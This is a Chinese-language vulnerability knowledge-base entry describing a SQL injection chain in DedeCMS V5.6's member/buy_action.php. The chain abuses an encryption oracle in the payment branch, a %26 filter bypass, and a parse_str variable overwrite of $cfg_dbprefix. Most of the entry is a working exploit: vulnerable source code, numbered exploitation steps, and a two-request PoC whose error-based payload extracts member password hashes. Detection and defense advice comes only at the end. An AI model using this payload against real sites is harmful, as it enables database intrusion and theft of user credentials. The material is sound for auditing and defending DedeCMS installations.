---
id: web-generic-sqli-dedecms56-buy-action-parse-str-cfg-dbprefix-sqli
title: DedeCMS V5.6 member/buy_action.php 表前缀 SQL 注入：用支付分支回显的 pd_encode/pd_verify 当加密 oracle，%26 夹带 & 绕过 common.inc.php 前缀过滤，parse_str + foreach $$k 变量覆盖 $cfg_dbprefix
type: scenario
domain: web
path: web/generic/sqli
technique: dedecms56-buy-action-mchstrcode-oracle-parse-str-cfg-dbprefix-sqli
tags:
- php
- dedecms
- cms
- sqli
- parse-str
- variable-override
- mchstrcode
- encryption-oracle
- filter-bypass
- error-based-injection
- code-audit
- table-prefix
cve: []
severity: high
confidence: medium
affected_versions: DedeCMS V5.6
status: verified
created: '2026-12-20'
updated: '2026-12-20'
verification:
  verified_by: verifier-V1444
  verified_at: '2026-12-20T23:25:01+08:00'
  notes: 已对照原文与全部15张图片核对：mchStrCode 加密 oracle（pd_encode/pd_verify 回显）、%26 夹带 & 绕过 common.inc.php 前缀过滤、parse_str + foreach $$k 覆盖 $cfg_dbprefix 的表前缀报错注入链与原文一致，PoC 照录原文；affected_versions 已由含补丁说明的表述收紧为原文明确的 DedeCMS V5.6（V5.7.36 0225 补丁为修复说明，保留在正文）。未在真实环境复测。
url: /docs/web/generic/sqli/web-generic-sqli-dedecms56-buy-action-parse-str-cfg-dbprefix-sqli/
draft: false
kb_aliases:
- DedeCMS V5.6 SQL 注入
- DedeCMS buy_action.php SQL 注入
- cfg_dbprefix 变量覆盖注入
- mchStrCode 加密 oracle
- pr_encode pr_verify 回显
- pd_encode pd_verify
- parse_str 变量覆盖表前缀
- common.inc.php 前缀过滤绕过
- a=1%26cfg_dbprefix 绕过
- 表前缀 SQL 注入
---

## 一句话结论

DedeCMS V5.6 `member/buy_action.php` 的支付分支先把整个 `$_REQUEST` 拼成 `k=v&k=v` 串、用 `mchStrCode()` 加密后，经模板 `buy_action_payment.htm` 把密文 `pd_encode` 和 `md5("payment".$pd_encode.$cfg_cookie_encode)` 即 `pd_verify` 回显到 hidden 表单——相当于一个加密 oracle；攻击者先用 `a=1%26cfg_dbprefix=<SQL 注入>` 把 `&` 藏在普通参数值里，绕过 `common.inc.php` 对「值以 cfg_、GLOBALS、_GET、_POST、_COOKIE 开头」的拦截，再把回显的 `pd_encode/pd_verify` 原样交回：`parse_str(mchStrCode($pd_encode,'DECODE'),$mch_Post)` 后 `foreach($mch_Post as $k=>$v) $$k=$v` 覆盖出 `$cfg_dbprefix`，`#@__member_operation` 的表前缀处被拼进注入 → 报错注入读 `dede_member.pwd`。

## 原理

- **sink（图 6，buy_action.php 第 1–12 行）**：

```php
if(isset($pd_encode) && isset($pd_verify) && md5("payment".$pd_encode.$cfg_cookie_encode) == $pd_verify)
{
    parse_str(mchStrCode($pd_encode,'DECODE'),$mch_Post);
    foreach($mch_Post as $k => $v) $$k = $v;
    $row = $dsql->GetOne("SELECT * FROM #@__member_operation WHERE mid='$mid' And sta=0 AND product='$product'");
    ...
    $buyid = $row['buyid'];
}
```

  `#@__` 会被 `$dsql` 替换为全局 `$cfg_dbprefix`；`parse_str` 写入 `$mch_Post` 的每个键经 `$$k = $v` 注册成同名变量，攻击者在解密串里放 `cfg_dbprefix=...` 就把表前缀改成任意串，拼进 `SELECT * FROM #@__member_operation WHERE ...` 形成 SQL 注入（原文 payload 用 `FLOOR(RAND(0)2)` 的 GROUP BY 报错带出 `pwd`）。

- **mchStrCode（V5.6 源码，图 7）**：

```php
function mchStrCode($string,$action='ENCODE')
{
    $key    = substr(md5($_SERVER["HTTP_USER_AGENT"].$GLOBALS['cfg_cookie_encode']),8,18);
    $string = $action == 'ENCODE' ? $string : base64_decode($string);
    $len    = strlen($key);
    $code   = '';
    for($i=0; $i<strlen($string); $i++)
    {
        $k     = $i % $len;
        $code .= $string[$i] ^ $key[$k];
    }
    $code = $action == 'DECODE' ? $code : base64_encode($code);
    return $code;
}
```

  ENCODE = `base64(明文 XOR 18 字节 key)`，DECODE 反之；key = `md5(HTTP_USER_AGENT . cfg_cookie_encode)` 的第 8–25 位（`substr(...,8,18)`）。User-Agent 可控，但 `cfg_cookie_encode` 是站点密文，不知道它就造不出合法密文和校验值。

- **为什么需要加密 oracle**：第一段 if 要求 `md5("payment".$pd_encode.$cfg_cookie_encode) == $pd_verify`，而 `cfg_cookie_encode` 来自安装时的 `install/index.php`（变量 `$rnd_cookieEncode`）。旧版生成式（图 9）形如 `chr(mt_rand(ord('A'),ord('Z')))...mt_rand(1000,9999).chr(...)`，可能组合约 26^6×(9999−1000)=2,779,933,068,224，用户界面只能拿到它的 md5，用 GPU/字典暴力破解可行但很耗时间（原文判断不划算）。补丁 V5.7.36（图 3「加强字符串加密函数提升安全性」、图 4 红行）把该生成方式和 `mchStrCode` 换成了 md5 派生 fixedkey/egiskeys/runtokey 加过期时间的更强编码。
- **支付分支就是加密 oracle（图 10/11）**：`if(!isset($paytype))` 分支里

```php
$pr_encode = '';
foreach($_REQUEST as $key => $val)
{
    $pr_encode .= $pr_encode ? "&$key=$val" : "$key=$val";
}
$pr_encode = str_replace('=', '', mchStrCode($pr_encode));
$pr_verify = md5("payment".$pr_encode.$cfg_cookie_encode);
$tpl->LoadTemplate(DEDEMEMBER.'/templets/buy_action_payment.htm');
```

  模板（图 11）把两个值原样回显：`<input type="hidden" name="pd_encode" value="<?php echo $pr_encode;?>">` 与 `name="pd_verify"` 的同款行。于是提交任意参数，响应源码里就拿到服务器帮我们加密并算好签名的 `pd_encode/pd_verify`（图 13）；`str_replace('=','',...)` 只删 base64 的 `=` 填充，不影响 `&` 分隔。
- **common.inc.php 前缀过滤与 %26 绕过（图 12）**：`_RunMagicQuotes()` 里 `if(strlen($svar)>0 && preg_match('#^(cfg_|GLOBALS|_GET|_POST|_COOKIE)#',$svar)) exit('Request var not allow!');`——提交内容以 `cfg_` 等开头的被拦。把 `&` 写成 `%26` 夹进普通参数 `a` 的值：`...&a=1%26cfg_dbprefix=<payload>`，过滤时看到的是 `a` 这个参数（值以 `1` 开头）→ 放行；随后 `foreach($_REQUEST)` 把它拼回 `a=1&cfg_dbprefix=...` 串交给 mchStrCode，最终 `parse_str()` 时值里的 `&` 成为分隔符，拆出独立的 `cfg_dbprefix` 变量（原文称之为 `$_REQUEST` 与 `parse_str` 解析内容的差异特性）。
- **两步成链**：① 请求 `product=card&pid=1&a=1%26cfg_dbprefix=<payload>`：`product/pid` 让流程进入支付分支，响应回显 `pd_encode/pd_verify`（随 Cookie/UA 不同而不同）；② 请求 `?pd_encode=<上一步回显>&pd_verify=<上一步回显>`：命中第一段 if 的验签 → 解密 → parse_str → `$$k` 覆盖 `$cfg_dbprefix` → `#@__member_operation` 被改成 `dede_member_operation WHERE 1=@'...union...` 的报错注入。

## 触发条件

- DedeCMS V5.6（原文所选版本；V5.7.36 正式版 0225 常规更新补丁加强了 `member/buy_action.php` 的字符串加密函数）。
- `member/buy_action.php` 可访问，且能按原文参数进入 `if(!isset($paytype))` 支付分支；模板 `buy_action_payment.htm` 会把 `$pr_encode/$pr_verify` 回显到 hidden 字段。
- 不知道 `cfg_cookie_encode`，但支付分支可当作加密/签名 oracle 使用。
- 可通过 GET 传入 `%26` 编码的 `&`，且 `common.inc.php` 的过滤只是 `^(cfg_|GLOBALS|_GET|_POST|_COOKIE)#` 前缀匹配 + `_RunMagicQuotes`。

## 利用步骤

1. 审计 `member/buy_action.php`：确认第一段 `isset($pd_encode) && isset($pd_verify)` 分支里 `parse_str(mchStrCode($pd_encode,'DECODE'),$mch_Post)` + `foreach(... ) $$k = $v`，以及随后 `$dsql->GetOne("SELECT * FROM #@__member_operation WHERE ...")` 的 `#@__` 表前缀。
2. 找到回显源：`if(!isset($paytype))` 分支把 `$_REQUEST` 拼成 `$pr_encode`，`str_replace('=','',mchStrCode($pr_encode))` 生成 `pd_encode`，`md5("payment".$pr_encode.$cfg_cookie_encode)` 生成 `pd_verify`，经 `buy_action_payment.htm` 输出。
3. 构造第一步请求：`product=card&pid=1&a=1%26cfg_dbprefix=<payload>`。`%26` 让 `cfg_dbprefix` 挂在普通参数 `a` 的值里，绕过 `^(cfg_|...)#` 前缀过滤；`parse_str` 阶段 `&` 重新成为分隔符拆出 `cfg_dbprefix`。
4. 从响应 HTML 的 hidden 字段读回服务器回显的 `pd_encode`、`pd_verify`（图 13 示例：`pd_verify=db529daf866c54fd11a0ed85d1dbbc06`、`aid=M2T1530260070RN316`，各人 Cookie/UA 不同，须现场生成）。
5. 第二步请求：`member/buy_action.php?pd_encode=<pd_encode>&pd_verify=<pd_verify>` → 验签通过 → 解密串 `parse_str` 后 `$cfg_dbprefix` 被覆盖为 payload → 在 `#@__member_operation` 表前缀处注入，报错带出 `(SELECT pwd FROM dede_member LIMIT 0,1)`。
6. 可换 payload 读更多数据；原文示范读 `dede_member.pwd`。

## PoC

```text
# 第一步：提交含 %26 夹带的 cfg_dbprefix 注入串，让支付分支回显加密后的 pd_encode/pd_verify
GET /member/buy_action.php?product=card&pid=1&a=1%26cfg_dbprefix=dede_member_operation WHERE 1=@'/!12345union/ select 1,2,3,4,5,6,7,8,9,10 FROM (SELECT COUNT(),CONCAT( (SELECT pwd FROM dede_member LIMIT 0,1),FLOOR(RAND(0)2))x FROM INFORMATION_SCHEMA.CHARACTER_SETS GROUP BY x)a %23

# 响应 HTML（buy_action_payment.htm）里出现类似：
#   <input type="hidden" name="pd_encode" value="<服务器加密后的密文>">
#   <input type="hidden" name="pd_verify" value="<md5(payment + pd_encode + cfg_cookie_encode)>">

# 第二步：把第一步回显的密文与签名原样交回
GET /member/buy_action.php?pd_encode=<上一步 pd_encode>&pd_verify=<上一步 pd_verify>
→ if(isset($pd_encode) && isset($pd_verify) && md5("payment".$pd_encode.$cfg_cookie_encode) == $pd_verify)
→ parse_str(mchStrCode($pd_encode,'DECODE'), $mch_Post) → foreach $$k=$v → $cfg_dbprefix = dede_member_operation WHERE 1=@'...union... %23
→ SELECT * FROM dede_member_operation WHERE 1=@'...union... a #' And sta=0 AND product='card' → 报错注入
```

说明：以上 payload 照录原文（原文的 `RAND(0)2`、`/!12345union/` 疑似网页转码丢了 `*`，按 MySQL 语法分别为 `RAND(0)*2` 与 `/*!12345union*/`；实际请求需把空格等做 URL 编码）。原文正文还给出了一条第二步的完整 URL 实例（`pd_encode` 为很长的 base64 串、`pd_verify=fbe183b4c5a69ac7fb394a4b5cd5cfcb`），因每人 Cookie/User-Agent 不同，密文不可复用，须先执行第一步取回显值。

## 变体与关联

- 结构近乎同款的另一 CMS 链：[[web-generic-sqli-phpcms960-down-ak-parse-str]]（sys_auth 加密 `a_k` → parse_str 变量覆盖 `$id` → get_one/sqls 注入，swfupload_json 当加密 oracle）。
- 同类 `cfg_|GLOBALS` 前缀黑名单的其它绕过：[[web-php-var-overwrite-superglobal-key-cookie-isset-globals-bypass]]（超全局名作参数键 / 同名 Cookie 短路）。
- 其它 parse_str 变量覆盖：[[web-php-var-overwrite-parse-str-querystring-key-check]]、[[web-php-rce-webshell-extract-parse-str-overwrite-backtick-dshield]]。
- DedeCMS 其它注入/工具链：[[web-generic-sqli-dedecms-v6-sys-admin-user-delete]]（后台删除管理员 id 注入，safecode 用到 `cfg_cookie_encode`）。
- 同文另一条 parse_str 变量覆盖链（Referer 查询串覆盖 `$config` → 攻击者 MySQL）：[[web-generic-auth-parse-str-referer-config-overwrite-rogue-mysql-login-bypass]]。
- 变体：加密 oracle 也可在别的「把可控输入加密后回显」的分支找（如其他模板回显 `mchStrCode` 结果处）；注入点换成被 `$$k` 覆盖的其他全局变量（`$dsql`、`$mid`、`$product` 等）；`FLOOR(RAND(0)*2)` 可换 updatexml/extractvalue 报错或时间盲注。
- 边界：需要能进入支付分支并回显 hidden 字段的版本；V5.7.36 补丁已加强该加密函数；原文未说明会员登录态等前置，按目标实际流程为准。

## 检测与防御

- 检测：`buy_action.php` 请求中同时出现 `pd_encode`/`pd_verify`、`a=` 参数值内含 `%26`/`&cfg_dbprefix`、payload 含 `union`、`RAND(0)`、`INFORMATION_SCHEMA`、`@'` 等片段；`pd_encode` 为超长 base64 且含 `+`/`/`；支付分支请求的 `$_REQUEST` 里混入 `cfg_dbprefix` 键。
- 防御：升级到已加强 `mchStrCode` 的版本（V5.7.36 0225 补丁起）并同时修 `include/uploadsafe.inc.php`；不要把解密串 `parse_str` 后 `foreach $$k=$v` 注册成变量（改白名单键并 `intval`）；`#@__` 表前缀来自不可被请求覆盖的配置；`common.inc.php` 的前缀黑名单改为对变量名和值的白名单校验；WAF 拦 `%26cfg_`、`cfg_dbprefix` 出现在值中的请求；DB 报错不回显。
